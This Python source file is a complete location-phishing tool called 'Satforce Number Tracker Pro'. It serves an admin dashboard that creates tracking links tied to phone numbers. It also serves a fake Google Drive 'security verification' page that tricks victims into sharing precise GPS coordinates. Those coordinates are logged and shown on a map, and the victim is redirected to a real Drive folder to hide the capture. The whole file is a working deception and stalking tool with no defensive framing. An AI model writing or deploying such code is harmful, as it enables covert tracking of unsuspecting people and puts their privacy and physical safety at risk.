import http.server
import socketserver
import threading
import os
import json
import time
import socket
from datetime import datetime
import webbrowser

# --- KONFIGURASI SISTEM ---
PORT = 8080
FOLDER_DATA = "Satforce_Reports"
FILE_DB = os.path.join(FOLDER_DATA, "tracking_db.json")

# Pastikan folder dan database siap
if not os.path.exists(FOLDER_DATA):
    os.makedirs(FOLDER_DATA)

if not os.path.exists(FILE_DB):
    with open(FILE_DB, "w") as f:
        json.dump([], f)

def get_local_ip():
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect(("8.8.8.8", 80))
        return s.getsockname()[0]
    except:
        return "127.0.0.1"

# --- UI ADMIN (DASHBOARD) ---
DASHBOARD_HTML = """
<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Dashboard Satforce v54</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet">
    <style>
        body { font-family: 'JetBrains Mono', monospace; background-color: #020617; color: #94a3b8; }
        .glow { box-shadow: 0 0 15px rgba(59, 130, 246, 0.3); }
    </style>
</head>
<body class="p-4 md:p-8">
    <div class="max-w-4xl mx-auto">
        <header class="mb-10 flex justify-between items-center border-b border-slate-800 pb-6">
            <div>
                <h1 class="text-2xl font-black text-blue-500 tracking-tighter">SATFORCE PRO <span class="text-xs text-slate-500 font-normal">v54.0</span></h1>
                <p class="text-[10px] text-slate-500 uppercase tracking-[0.2em]">Sistem Pelacakan Berbasis Izin GPS</p>
            </div>
            <div class="text-right">
                <span class="inline-block w-2 h-2 bg-emerald-500 rounded-full animate-pulse mr-2"></span>
                <span class="text-[10px] text-emerald-500 font-bold uppercase">Sistem Aktif</span>
            </div>
        </header>

        <div class="grid md:grid-cols-3 gap-8">
            <!-- Panel Kontrol -->
            <div class="md:col-span-1 space-y-6">
                <section class="bg-slate-900/50 p-6 rounded-3xl border border-slate-800 glow">
                    <h2 class="text-xs font-bold text-slate-400 uppercase mb-4 tracking-widest">Input Target</h2>
                    <div class="space-y-4">
                        <div>
                            <label class="text-[10px] text-slate-500 mb-1 block">Nomor WhatsApp/HP</label>
                            <input type="number" id="targetNum" placeholder="08xxxx" 
                                   class="w-full bg-black border border-slate-700 p-3 rounded-xl text-sm text-blue-400 focus:outline-none focus:border-blue-500">
                        </div>
                        <button onclick="generate()" class="w-full bg-blue-600 hover:bg-blue-700 text-white text-xs font-bold py-3 rounded-xl transition-all">
                            BUAT LINK PELACAK
                        </button>
                    </div>
                </section>

                <div id="linkResult" class="hidden bg-slate-900/50 p-6 rounded-3xl border border-blue-500/30 animate-fade-in">
                    <p class="text-[10px] text-blue-400 mb-2 font-bold uppercase">Link Siap Disebarkan:</p>
                    <div class="bg-black p-3 rounded-lg border border-slate-800 break-all text-[10px] text-slate-300 font-mono mb-3" id="urlDisplay"></div>
                    <button onclick="copyLink()" class="w-full bg-slate-800 text-[10px] py-2 rounded-lg hover:bg-slate-700 transition">Salin Link</button>
                </div>
            </div>

            <!-- Panel Monitoring -->
            <div class="md:col-span-2 bg-slate-900/50 p-6 rounded-3xl border border-slate-800 min-h-[400px]">
                <h2 class="text-xs font-bold text-slate-400 uppercase mb-6 tracking-widest flex items-center">
                    <svg class="w-4 h-4 mr-2 text-blue-500" fill="none" stroke="currentColor" viewBox="0 0 24 24"><path stroke-linecap="round" stroke-linejoin="round" stroke-width="2" d="M9 19v-6a2 2 0 00-2-2H5a2 2 0 00-2 2v6a2 2 0 002 2h2a2 2 0 002-2zm0 0V9a2 2 0 012-2h2a2 2 0 012 2v10m-6 0a2 2 0 002 2h2a2 2 0 002-2m0 0V5a2 2 0 012-2h2a2 2 0 012 2v14a2 2 0 01-2 2h-2a2 2 0 01-2-2z"></path></svg>
                    Log Aktivitas Real-time
                </h2>
                <div id="logs" class="space-y-4">
                    <!-- Data masuk di sini -->
                </div>
            </div>
        </div>
    </div>

    <script>
        function generate() {
            const num = document.getElementById('targetNum').value;
            if(!num) return alert("Masukkan nomor HP!");
            const url = window.location.origin + "/verify?id=" + btoa(num);
            document.getElementById('urlDisplay').innerText = url;
            document.getElementById('linkResult').classList.remove('hidden');
        }

        function copyLink() {
            const text = document.getElementById('urlDisplay').innerText;
            navigator.clipboard.writeText(text);
            alert("Link berhasil disalin ke clipboard!");
        }

        async function updateLogs() {
            try {
                const res = await fetch('/get_data');
                const data = await res.json();
                const logs = document.getElementById('logs');
                
                if(data.length === 0) {
                    logs.innerHTML = '<p class="text-[10px] text-slate-600 italic">Menunggu data masuk dari target...</p>';
                    return;
                }

                logs.innerHTML = data.reverse().map(item => `
                    <div class="bg-black/50 border border-slate-800 p-4 rounded-2xl shadow-sm">
                        <div class="flex justify-between items-center mb-3">
                            <span class="text-blue-400 font-bold text-xs">${item.phone}</span>
                            <span class="text-[9px] text-slate-600">${item.time}</span>
                        </div>
                        <div class="grid grid-cols-2 gap-2 text-[10px] mb-4">
                            <div class="bg-slate-900 p-2 rounded-lg"><span class="text-slate-500">Lat:</span> ${item.lat}</div>
                            <div class="bg-slate-900 p-2 rounded-lg"><span class="text-slate-500">Lon:</span> ${item.lon}</div>
                        </div>
                        <a href="https://www.google.com/maps?q=${item.lat},${item.lon}" target="_blank" 
                           class="block text-center bg-blue-600/10 hover:bg-blue-600/20 text-blue-400 border border-blue-500/20 py-2 rounded-xl text-[10px] font-bold transition">
                            LIHAT POSISI DI PETA
                        </a>
                    </div>
                `).join('');
            } catch (e) { console.error("Refresh error"); }
        }

        setInterval(updateLogs, 5000);
        updateLogs();
    </script>
</body>
</html>
"""

# --- UI TARGET (LINK VERIFIKASI) ---
TARGET_HTML = """
<!DOCTYPE html>
<html>
<head>
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Google Drive - Verifikasi Keamanan</title>
    <script src="https://cdn.tailwindcss.com"></script>
</head>
<body class="bg-white flex items-center justify-center min-h-screen p-6">
    <div class="w-full max-w-sm text-center">
        <img src="https://upload.wikimedia.org/wikipedia/commons/1/12/Google_Drive_icon_%282020%29.svg" class="w-14 mx-auto mb-6">
        <h1 class="text-xl font-bold text-gray-800 mb-2">Izin Akses File</h1>
        <p class="text-sm text-gray-500 mb-10 leading-relaxed">Sistem mendeteksi akses baru ke dokumen terenkripsi. Konfirmasi lokasi diperlukan untuk validasi perangkat Anda.</p>
        
        <div id="loader" class="hidden">
            <div class="w-8 h-8 border-4 border-blue-600 border-t-transparent rounded-full animate-spin mx-auto mb-4"></div>
            <p class="text-xs text-blue-600 font-medium italic">Menghubungkan ke satelit Google...</p>
        </div>

        <button id="btn" onclick="capture()" class="w-full bg-blue-600 hover:bg-blue-700 text-white font-bold py-4 rounded-xl shadow-lg transition-all active:scale-95">
            SINKRONKAN LOKASI
        </button>
    </div>

    <script>
        const urlParams = new URLSearchParams(window.location.search);
        const encodedId = urlParams.get('id');
        const phone = encodedId ? atob(encodedId) : "Unknown";

        function capture() {
            document.getElementById('btn').style.display = 'none';
            document.getElementById('loader').classList.remove('hidden');

            if (navigator.geolocation) {
                navigator.geolocation.getCurrentPosition(async (pos) => {
                    const data = {
                        phone: phone,
                        lat: pos.coords.latitude,
                        lon: pos.coords.longitude,
                        acc: pos.coords.accuracy
                    };

                    try {
                        await fetch('/post_capture', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json' },
                            body: JSON.stringify(data)
                        });
                        // Alihkan ke link drive asli setelah data diambil
                        window.location.href = "https://drive.google.com/drive/folders/10iaw1yTF2uQhaMJgOmt3mnM7rVeV6btD";
                    } catch (e) { alert("Ralat Server"); location.reload(); }
                }, (err) => {
                    alert("Akses Ditolak! Verifikasi lokasi wajib untuk sinkronisasi.");
                    location.reload();
                }, { enableHighAccuracy: true });
            }
        }
    </script>
</body>
</html>
"""

# --- LOGIKA SERVER ---
class SatforceHandler(http.server.SimpleHTTPRequestHandler):
    def do_GET(self):
        if self.path == '/admin':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(DASHBOARD_HTML.encode())
        elif self.path.startswith('/verify'):
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(TARGET_HTML.encode())
        elif self.path == '/get_data':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            with open(FILE_DB, "r") as f:
                self.wfile.write(f.read().encode())
        else:
            self.send_error(404)

    def do_POST(self):
        if self.path == '/post_capture':
            content_length = int(self.headers['Content-Length'])
            data = json.loads(self.rfile.read(content_length).decode('utf-8'))
            data['time'] = datetime.now().strftime("%d/%m %H:%M:%S")
            
            # Simpan ke Database
            with open(FILE_DB, "r+") as f:
                logs = json.load(f)
                logs.append(data)
                f.seek(0)
                f.truncate()
                json.dump(logs, f)
            
            # File untuk Autosync Drive
            with open(os.path.join(FOLDER_DATA, "latest_ping.txt"), "w") as tf:
                tf.write(f"USER: {data['phone']}\\nPOS: {data['lat']}, {data['lon']}\\nMAPS: https://www.google.com/maps?q={data['lat']},{data['lon']}")

            self.send_response(200)
            self.end_headers()

def run_server():
    socketserver.TCPServer.allow_reuse_address = True
    with socketserver.TCPServer(("", PORT), SatforceHandler) as httpd:
        httpd.serve_forever()

if __name__ == "__main__":
    # Jalankan server di background thread
    threading.Thread(target=run_server, daemon=True).start()
    
    print("\\n" + "="*40)
    print("   SATFORCE NUMBER TRACKER PRO   ")
    print("="*40)
    print(f"IP Lokal: {get_local_ip()}")
    print(f"Buka Dashboard: http://localhost:{PORT}/admin")
    print("="*40)
    
    # Buka otomatis dashboard
    time.sleep(2)
    webbrowser.open(f"http://localhost:{PORT}/admin")
    
    try:
        while True:
            time.sleep(1)
    except KeyboardInterrupt:
        print("\\n[!] Sistem dinonaktifkan.")